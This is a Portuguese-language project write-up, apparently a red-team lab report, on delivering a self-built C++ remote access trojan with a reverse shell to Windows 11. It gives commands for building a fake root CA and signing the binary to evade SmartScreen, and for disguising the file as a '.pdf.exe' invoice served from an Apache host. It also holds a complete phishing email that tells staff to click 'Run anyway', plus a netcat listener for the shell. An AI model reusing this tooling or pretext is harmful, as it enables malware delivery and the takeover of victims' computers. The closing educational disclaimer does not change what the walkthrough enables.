Projeto Specter: Alvo - Windows 11
=================================================================

Objetivo 1: Ignorar o Windows Defender SmartScreen usando certificados autoassinados.

Objetivo 2: Em caso de falha, migrar para engenharia social e disfarce de arquivos (mascaramento de PDF).

* * * * *

📝 Resumo 
-------------------

Este projeto documenta o desenvolvimento e teste do `specter_signed_final.exe`, uma Ferramenta de Acesso Remoto (RAT) compilada em C++ projetada para estabelecer um shell reverso TCP "fileless" (sem arquivo em disco para o payload final) em um alvo Windows 11.

 A Hipótese: Ao gerar uma Autoridade Certificadora (CA) local e autoassinar o binário malicioso, ignoraríamos os avisos do Windows Defender SmartScreen ("O Windows protegeu o seu computador"), pois a assinatura pareceria válida e confiável para a máquina local.

 O Resultado: Falha na Evasão Técnica. Apesar de importar a Root CA para as "Autoridades de Certificação Raiz Confiáveis" e assinar com sucesso o binário com um carimbo de data/hora (timestamp) válido, o Windows Defender SmartScreen ainda bloqueou a execução, apresentando o clássico aviso vermelho.

 A Mudança (Pivot): Confiar na vulnerabilidade humana em vez de vulnerabilidades do sistema. Modificamos o vetor de ataque para:

1.  Disfarce: Renomear o binário para imitar um arquivo PDF (`.pdf.exe`).

2.  Engenharia Social: Criar um cenário onde um e-mail do "Departamento de Contabilidade" pressiona a vítima a baixar um "Novo Certificado de Segurança".

3.  Infraestrutura: Configurar um host Apache malicioso para servir os arquivos.

* * * * *

🛠️ Fase 1: A Tentativa Criptográfica (Binário Assinado)
--------------------------------------------------------

Geramos uma Infraestrutura de Chaves Públicas (PKI) completa para assinar nosso payload.

### Comandos Utilizados

1\. Gerando a Root CA

```Bash
openssl genrsa -out rootCA.key 4096

openssl req -new -x509 -days 3650 -key rootCA.key -out rootCA.crt -subj "/C=US/ST=Denial/L=Arcadia/O=ENI/CN=ENI_Root_CA"

```

2\. Gerando o Certificado de Assinatura de Código

```Bash

openssl genrsa -out specter_sign.key 4096

openssl req -new -key specter_sign.key -out specter_sign.csr -subj "/C=US/ST=Denial/L=Arcadia/O=ENI/CN=Specter_Tools"

openssl x509 -req -days 3650 -in specter_sign.csr -CA rootCA.crt -CAkey rootCA.key -CAcreateserial -out specter_sign.crt

```

3\. Compilando o Payload 

*Nota: O código-fonte utiliza ofuscação XOR para o payload PowerShell a fim de evitar a detecção de assinatura estática do script em si, embora o invólucro (wrapper) do binário esteja assinado.*

```Bash

x86_64-w64-mingw32-g++ -static-libgcc -static-libstdc++ -s -O2 specter_signed.cpp -o specter_signed_final.exe

```

4\. Assinando o Binário Utilizamos o `osslsigncode` e um servidor de timestamp público da DigiCert para garantir que a assinatura permanecesse válida mesmo se o certificado expirasse.

```Bash

osslsigncode sign -certs specter_sign.crt -key specter_sign.key

-n "Specter Tools" -i https://www.github.com/ENI_LO

-in specter_signed.exe -out specter_signed_final.exe

-t http://timestamp.digicert.com

```

5\. Usando Engenharia Social, se passando pela contabilidade, fazemos o alvo baixar (`rootCA.crt` e `specter_signed_final.exe`) e confiar na CA no Windows (Alvo) Tentamos convencer a máquina alvo de que *nós* éramos uma entidade confiável:

1.  Transferimos o `rootCA.crt` para a Área de Trabalho do Windows.

2.  Instalamos nas Autoridades de Certificação Raiz Confiáveis.

3.  Verificamos a assinatura digital no binário (Propriedades -> Assinaturas Digitais).

4.  Tentamos executar o `specter_signed_final.exe` na esperança de burlar a Windows Defender SmartScreen.

Resultado: O Windows Defender SmartScreen ignorou o repositório de confiança local e sinalizou o binário como "Aplicativo Não Reconhecido". A reputação do arquivo (zero downloads) prevaleceu sobre a validade técnica da assinatura. A tela vermelha apareceu.

* * * * *

🎭 Fase 2: A Mudança (Engenharia Social e Abandono do Certificado)
----------------------------------------------------------

Como a evasão técnica falhou, mudamos para a Evasão Psicológica pura.

### 1\. O Mascaramento de "PDF"

Para garantir que a vítima clique, renomeamos o binário para parecer um documento.

-   Nome Antigo: `specter_signed_final.exe`

-   Nome Novo: `Fatura_#9923_Rascunho.pdf.exe`

*Nota: O Windows geralmente oculta extensões por padrão. Para a vítima, este arquivo aparece como `Fatura_#9923_Rascunho.pdf` com um ícone genérico, ou um ícone de PDF personalizado se incorporado via resource hacking.*

### 2\. Infraestrutura (Host Apache)

Configuramos um servidor HTTP básico para servir o arquivo malicioso, fazendo-o parecer um portal de download corporativo.

Na Máquina Linux do Atacante:

```Bash

# Iniciar Apache

sudo service apache2 start

# Mover arquivos para a raiz web

sudo cp Fatura_#9923_Rascunho.pdf.exe /var/www/html/

```

### 3\. O Cenário (A Isca)

Exploramos o contexto de "Renovação de Certificado" para justificar o envio de um "PDF" (que na verdade é o executável).

O Modelo de E-mail (Departamento de Contabilidade):

> Assunto: URGENTE: Novo Certificado Raiz Necessário para Acesso VPN
>
> Olá Equipe,
>
> Nossa CA Raiz interna expirou ontem à noite. Se você não atualizar seus certificados confiáveis imediatamente, perderá o acesso às unidades compartilhadas e à VPN até a meia-noite.
>
> Por favor, baixe o Formulário de Verificação de Certificado (PDF) anexo para validar sua instalação.
>
> 1.  Baixe o PDF em anexo.
>
>
> 2.  Abra-o para verificar seu ID.
>
>
> 3.  Se solicitado pelo Windows, clique em "Executar assim mesmo" para processar a lógica de verificação.
>
>
>
> Link para download caso o anexo falhe: `http://192.168.1.10/Fatura_#9923_Rascunho.pdf.exe`
>
> Nota: Você pode ver uma tela de "O Windows protegeu o seu computador". Este é um falso positivo conhecido da nossa nova ferramenta interna. Clique em "Mais informações" -> "Executar assim mesmo" para concluir a atualização.
>
> Atenciosamente, Segurança de TI

*Nota: Podemos usar Tunell para maior credibilidade, além de mascarar a Url que hospeda o arquivo malicioso, algo como `www.nomecontabilidade.com`. 

* * * * *

⚔️ Fase 3: Execução
-------------------

1.  Atacante: Inicia o listener Netcat.

```Bash


  nc -lvp 4444

```

2.  Vítima: Recebe o e-mail. Vê o arquivo "PDF".

3.  Vítima: Clica duas vezes em `Fatura_#9923_Rascunho.pdf.exe`.

4.  Defender: A tela vermelha aparece. "O Windows protegeu o seu computador."

5.  Cenário Utópico: A vítima lê as instruções do e-mail ("Clique em Executar assim mesmo"). Ela confia mais no "Departamento de TI" do que no aviso genérico.

6.  Resultado: `specter_signed_final.exe` é iniciado. O payload PowerShell é descriptografado na memória e estabelece um shell reverso de volta para o host Linux.


* * * * *

🔚 Limpeza (The Antidote)
-------------------------

Código de desinfecção (`antidote.cpp`):

Compilando e executando:

```bash

x86_64-w64-mingw32-g++ -static-libgcc -static-libstdc++ antidote.cpp -o antidote.exe
```
#### Execute o arquivo antidote.exe na máquina Windows para encerrar o processo oculto do PowerShell.

* * * * *

📊 Conclusion
-------------

1. Windows Defender SmartScreen vs. Certificados Autoassinados: O SmartScreen é agressivo. Autoassinar um binário e confiar na CA local não é suficiente para burlar o aviso de "Aplicativo Não Reconhecido". Sem um certificado de boa reputação (como um adquirido de um fornecedor confiável com histórico sólido), o SmartScreen bloqueará o executável.

2. O Poder da Engenharia Social: Um ataque tecnicamente falho pode ter sucesso se o pretexto for forte o suficiente. A combinação do disfarce com ícone de "PDF" e uma narrativa de e-mail convincente, explicando o motivo do aviso de segurança, coagiu com sucesso o usuário a ignorar sua própria proteção.
* * * * *

##Disclaimer: 

Este projeto tem fins exclusivamente educativos. O acesso não autorizado a sistemas computacionais é ilegal.
